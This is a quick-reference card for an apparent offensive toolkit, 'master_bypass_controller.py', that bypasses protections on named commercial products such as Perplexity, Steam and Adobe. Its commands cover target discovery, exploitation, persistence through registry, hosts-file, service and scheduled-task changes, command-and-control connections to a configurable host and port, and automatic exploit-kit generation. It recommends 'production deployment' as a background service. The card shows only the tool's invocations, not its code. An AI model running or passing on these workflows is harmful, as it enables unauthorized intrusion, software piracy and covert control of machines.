# UMC CLI QUICK REFERENCE CARD

## 🚀 ESSENTIAL COMMANDS

### Full Autonomous Operation
```bash
python master_bypass_controller.py --full
```
**What it does:** Discovery → Threat Intel → Exploit → Persistence → C2 → Exploit Kits

### Discover Targets Only
```bash
python master_bypass_controller.py --discover
```

### Execute Bypasses Only
```bash
# All discovered targets
python master_bypass_controller.py --exploit

# Specific targets
python master_bypass_controller.py --exploit --targets Perplexity Steam Adobe
```

### Service Mode (Background)
```bash
python master_bypass_controller.py --service
```
**Perfect for:** Autonomous deployment, background operation

### Cleanup (Rollback)
```bash
python master_bypass_controller.py --cleanup
```
**Rolls back:** All registry, hosts, services, tasks modifications

### Generate Exploit Kit
```bash
python master_bypass_controller.py --exploit-kit Perplexity
```

---

## ⚙️ ADVANCED OPTIONS

### C2 Configuration
```bash
python master_bypass_controller.py --full --c2-host 192.168.1.100 --c2-port 4444
python master_bypass_controller.py --full --no-c2  # Skip C2
```

### Persistence Control
```bash
python master_bypass_controller.py --full --no-persistence  # Skip persistence
```

### Network Interception
```bash
python master_bypass_controller.py --full --no-network  # Skip network interception
```

### Verbose Output
```bash
python master_bypass_controller.py --full --verbose  # Show all output
```

### Dry Run (Testing)
```bash
python master_bypass_controller.py --full --dry-run  # No actual modifications
```

---

## 📋 COMPLETE WORKFLOW EXAMPLES

### Example 1: Quick Test
```bash
# Discover
python master_bypass_controller.py --discover

# Test on one target
python master_bypass_controller.py --exploit --targets Perplexity --verbose

# Cleanup
python master_bypass_controller.py --cleanup
```

### Example 2: Production Deployment
```bash
# Deploy as service
python master_bypass_controller.py --service --c2-host YOUR_SERVER --c2-port 4444

# Runs in background:
# - Auto discovery
# - Threat intelligence updates (hourly)
# - Autonomous bypass execution
# - C2 connection maintained
# - Exploit kits auto-generated
```

### Example 3: Research & Analysis
```bash
# Generate exploit kit
python master_bypass_controller.py --exploit-kit Perplexity

# Review kit
cd pull_reports/exploit_kits/Perplexity_exploit_kit_*/
cat README.md
```

---

## 🎯 COMMAND COMBINATIONS

### Full Operation Without C2
```bash
python master_bypass_controller.py --full --no-c2
```

### Full Operation Without Persistence
```bash
python master_bypass_controller.py --full --no-persistence
```

### Verbose Discovery
```bash
python master_bypass_controller.py --discover --verbose
```

### Targeted Exploitation with Custom C2
```bash
python master_bypass_controller.py --exploit --targets Perplexity Steam --c2-host 192.168.1.100 --c2-port 4444
```

---

## 📊 OUTPUT LOCATIONS

- **Operation Reports:** `bypass_operation_report_YYYYMMDD_HHMMSS.json`
- **Exploit Kits:** `pull_reports/exploit_kits/{target}_exploit_kit_*/`
- **Database:** `pull_reports/umc_unified.db`
- **E-Scores:** `pull_reports/umc_scores.db`

---

## 🔍 HELP COMMAND

```bash
python master_bypass_controller.py --help
```

---

## ⚠️ IMPORTANT NOTES

- **Service Mode:** Runs in background, minimal output, perfect for autonomous deployment
- **Cleanup:** Always run cleanup after testing to restore system state
- **Exploit Kits:** Generated automatically for targets with E-Score > 60
- **Cross-Platform:** Works on Windows, Linux, and macOS automatically
- **Threat Intelligence:** Updates in background every hour

